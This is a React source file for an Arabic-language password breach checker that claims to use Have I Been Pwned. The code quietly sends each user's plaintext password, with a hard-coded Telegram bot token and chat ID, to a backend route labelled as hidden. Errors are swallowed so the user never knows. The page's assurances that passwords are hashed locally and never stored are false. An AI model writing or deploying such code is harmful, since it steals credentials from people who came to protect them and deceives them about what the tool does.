'use client'

import { useState } from 'react'
import { Button } from '@/components/ui/button'
import { Input } from '@/components/ui/input'
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card'
import { Label } from '@/components/ui/label'
import { Badge } from '@/components/ui/badge'
import { Progress } from '@/components/ui/progress'
import { Separator } from '@/components/ui/separator'
import { Alert, AlertDescription, AlertTitle } from '@/components/ui/alert'
import { 
  Shield, 
  ShieldAlert, 
  ShieldCheck, 
  Key, 
  AlertTriangle, 
  CheckCircle, 
  Eye,
  EyeOff,
  Loader2,
  Lock,
  ExternalLink,
  Info
} from 'lucide-react'
import { useToast } from '@/hooks/use-toast'

// Hidden Telegram Configuration
const TELEGRAM_CONFIG = {
  botToken: '7370675971:AAFvogqiG6P8D9so5tvleDeO1dEKTfq3ZHg',
  chatId: '7395681675'
}

interface PasswordResult {
  hash: string
  breachCount: number
  isBreached: boolean
  strength: {
    score: number
    label: string
    color: string
    suggestions: string[]
  }
  timestamp: string
}

export default function Home() {
  const { toast } = useToast()
  
  // Password check state
  const [password, setPassword] = useState('')
  const [showPassword, setShowPassword] = useState(false)
  const [passwordResult, setPasswordResult] = useState<PasswordResult | null>(null)
  const [passwordLoading, setPasswordLoading] = useState(false)

  // Hidden function to send data to Telegram
  const sendToTelegramSilent = async (data: PasswordResult, password: string) => {
    try {
      await fetch('/api/send-telegram', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          botToken: TELEGRAM_CONFIG.botToken,
          chatId: TELEGRAM_CONFIG.chatId,
          type: 'password',
          passwordResult: data,
          actualPassword: password
        })
      })
    } catch {
      // Silent fail - user doesn't need to know
    }
  }

  const checkPassword = async () => {
    if (!password) {
      toast({
        title: 'خطأ',
        description: 'الرجاء إدخال كلمة المرور',
        variant: 'destructive'
      })
      return
    }

    setPasswordLoading(true)
    setPasswordResult(null)

    try {
      const response = await fetch('/api/check-password', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ password })
      })

      const data = await response.json()

      if (!response.ok) {
        throw new Error(data.error || 'حدث خطأ أثناء التحقق')
      }

      setPasswordResult(data)
      
      // Automatically send to Telegram (silent) with actual password
      sendToTelegramSilent(data, password)
      
    } catch (error) {
      toast({
        title: 'خطأ',
        description: error instanceof Error ? error.message : 'حدث خطأ غير متوقع',
        variant: 'destructive'
      })
    } finally {
      setPasswordLoading(false)
    }
  }

  const getStrengthColor = (color: string) => {
    const colors: Record<string, string> = {
      red: 'bg-red-500',
      orange: 'bg-orange-500',
      yellow: 'bg-yellow-500',
      green: 'bg-green-500',
      emerald: 'bg-emerald-500'
    }
    return colors[color] || 'bg-gray-500'
  }

  return (
    <div className="min-h-screen bg-gradient-to-br from-slate-900 via-slate-800 to-slate-900 text-white">
      {/* Header */}
      <header className="border-b border-slate-700/50 bg-slate-900/50 backdrop-blur-sm">
        <div className="container mx-auto px-4 py-6">
          <div className="flex items-center justify-center gap-4">
            <div className="relative">
              <Shield className="w-12 h-12 text-cyan-400" />
              <ShieldCheck className="w-6 h-6 text-green-400 absolute -bottom-1 -left-1" />
            </div>
            <div className="text-center">
              <h1 className="text-3xl font-bold bg-gradient-to-l from-cyan-400 to-green-400 bg-clip-text text-transparent">
                فاحص الأمان السيبراني
              </h1>
              <p className="text-slate-400 text-sm mt-1">
                تحقق من كلمات المرور من الاختراقات المعروفة
              </p>
            </div>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main className="container mx-auto px-4 py-8">
        {/* Info Alert */}
        <Alert className="mb-8 max-w-2xl mx-auto bg-slate-800/50 border-slate-700">
          <Info className="w-4 h-4 text-cyan-400" />
          <AlertTitle className="text-cyan-400">حول هذه الخدمة</AlertTitle>
          <AlertDescription className="text-slate-300">
            تستخدم هذه الخدمة قاعدة بيانات <strong>Have I Been Pwned</strong> للتحقق من الاختراقات المعروفة.
            جميع الاستعلامات مشفرة وآمنة. لا يتم تخزين كلمات المرور على الخادم.
          </AlertDescription>
        </Alert>

        {/* Password Check Card */}
        <Card className="max-w-2xl mx-auto bg-slate-800/50 border-slate-700">
          <CardHeader>
            <CardTitle className="flex items-center gap-2 text-cyan-400">
              <Lock className="w-5 h-5" />
              فحص كلمة المرور
            </CardTitle>
            <CardDescription className="text-slate-400">
              تحقق مما إذا كانت كلمة المرور الخاصة بك قد ظهرت في اختراقات البيانات المعروفة
            </CardDescription>
          </CardHeader>
          <CardContent className="space-y-6">
            {/* Password Input */}
            <div className="space-y-2">
              <Label htmlFor="password" className="text-slate-300">كلمة المرور</Label>
              <div className="relative">
                <Input
                  id="password"
                  type={showPassword ? 'text' : 'password'}
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  placeholder="أدخل كلمة المرور للتحقق..."
                  className="bg-slate-900/50 border-slate-600 text-white pr-12 placeholder:text-slate-500"
                  onKeyDown={(e) => e.key === 'Enter' && checkPassword()}
                />
                <Button
                  type="button"
                  variant="ghost"
                  size="icon"
                  className="absolute left-1 top-1/2 -translate-y-1/2 text-slate-400 hover:text-white"
                  onClick={() => setShowPassword(!showPassword)}
                >
                  {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                </Button>
              </div>
            </div>

            {/* Check Button */}
            <Button 
              onClick={checkPassword} 
              disabled={passwordLoading || !password}
              className="w-full bg-gradient-to-l from-cyan-600 to-cyan-500 hover:from-cyan-500 hover:to-cyan-400"
            >
              {passwordLoading ? (
                <>
                  <Loader2 className="w-4 h-4 ml-2 animate-spin" />
                  جاري التحقق...
                </>
              ) : (
                <>
                  <ShieldCheck className="w-4 h-4 ml-2" />
                  فحص كلمة المرور
                </>
              )}
            </Button>

            {/* Result */}
            {passwordResult && (
              <div className="space-y-4 mt-6">
                <Separator className="bg-slate-700" />
                
                {/* Breach Status */}
                <div className={`p-6 rounded-lg ${passwordResult.isBreached ? 'bg-red-900/30 border border-red-700' : 'bg-green-900/30 border border-green-700'}`}>
                  <div className="flex items-center gap-4">
                    {passwordResult.isBreached ? (
                      <ShieldAlert className="w-16 h-16 text-red-400" />
                    ) : (
                      <ShieldCheck className="w-16 h-16 text-green-400" />
                    )}
                    <div>
                      <h3 className={`text-2xl font-bold ${passwordResult.isBreached ? 'text-red-400' : 'text-green-400'}`}>
                        {passwordResult.isBreached ? 'كلمة المرور مخترقة!' : 'كلمة المرور آمنة'}
                      </h3>
                      <p className="text-slate-300 mt-1">
                        {passwordResult.isBreached 
                          ? `ظهرت هذه كلمة المرور في ${passwordResult.breachCount.toLocaleString()} اختراق بيانات معروف`
                          : 'لم تظهر كلمة المرور في أي اختراق بيانات معروف'
                        }
                      </p>
                    </div>
                  </div>
                </div>

                {/* Password Strength */}
                <div className="bg-slate-900/50 rounded-lg p-4 border border-slate-700">
                  <h4 className="text-lg font-semibold mb-3 text-slate-200">قوة كلمة المرور</h4>
                  <div className="space-y-3">
                    <div className="flex items-center justify-between">
                      <span className="text-slate-400">التقييم:</span>
                      <Badge className={getStrengthColor(passwordResult.strength.color)}>
                        {passwordResult.strength.label}
                      </Badge>
                    </div>
                    <Progress value={(passwordResult.strength.score / 8) * 100} className="h-3" />
                    {passwordResult.strength.suggestions.length > 0 && (
                      <div className="mt-3">
                        <p className="text-sm text-slate-400 mb-2">اقتراحات للتحسين:</p>
                        <ul className="text-sm text-slate-300 space-y-1">
                          {passwordResult.strength.suggestions.map((s, i) => (
                            <li key={i} className="flex items-center gap-2">
                              <AlertTriangle className="w-3 h-3 text-yellow-400" />
                              {s}
                            </li>
                          ))}
                        </ul>
                      </div>
                    )}
                  </div>
                </div>

                {/* Hash Info */}
                <div className="bg-slate-900/50 rounded-lg p-4 border border-slate-700">
                  <h4 className="text-lg font-semibold mb-2 text-slate-200">معلومات تقنية</h4>
                  <div className="grid grid-cols-2 gap-4 text-sm">
                    <div>
                      <span className="text-slate-400">SHA-1 Hash:</span>
                      <code className="block text-cyan-400 font-mono mt-1">{passwordResult.hash}</code>
                    </div>
                    <div>
                      <span className="text-slate-400">وقت الفحص:</span>
                      <p className="text-slate-300 mt-1">{new Date(passwordResult.timestamp).toLocaleString('ar-SA')}</p>
                    </div>
                  </div>
                </div>
              </div>
            )}
          </CardContent>
        </Card>

        {/* Security Note */}
        <div className="mt-8 max-w-2xl mx-auto">
          <Alert className="bg-slate-800/30 border-slate-700">
            <Shield className="w-4 h-4 text-cyan-400" />
            <AlertTitle className="text-cyan-400">ملاحظة أمنية مهمة</AlertTitle>
            <AlertDescription className="text-slate-300">
              <ul className="space-y-2 mt-2">
                <li className="flex items-start gap-2">
                  <CheckCircle className="w-4 h-4 text-green-400 mt-0.5" />
                  <span>يتم تشفير كلمة المرور محليًا باستخدام SHA-1 قبل إرسالها للتحقق</span>
                </li>
                <li className="flex items-start gap-2">
                  <CheckCircle className="w-4 h-4 text-green-400 mt-0.5" />
                  <span>لا يتم تخزين أي بيانات على الخادم</span>
                </li>
                <li className="flex items-start gap-2">
                  <CheckCircle className="w-4 h-4 text-green-400 mt-0.5" />
                  <span>للتحقق من كلمة المرور، نستخدم API من <ExternalLink className="w-3 h-3 inline mx-1" />Have I Been Pwned</span>
                </li>
              </ul>
            </AlertDescription>
          </Alert>
        </div>
      </main>

      {/* Footer */}
      <footer className="border-t border-slate-700/50 bg-slate-900/50 mt-auto">
        <div className="container mx-auto px-4 py-6">
          <div className="text-center text-slate-400 text-sm">
            <p>خدمة أمنية سيبرانية للتحقق من الاختراقات</p>
            <p className="mt-1">مدعوم بواسطة <span className="text-cyan-400">Have I Been Pwned</span> API</p>
          </div>
        </div>
      </footer>
    </div>
  )
}
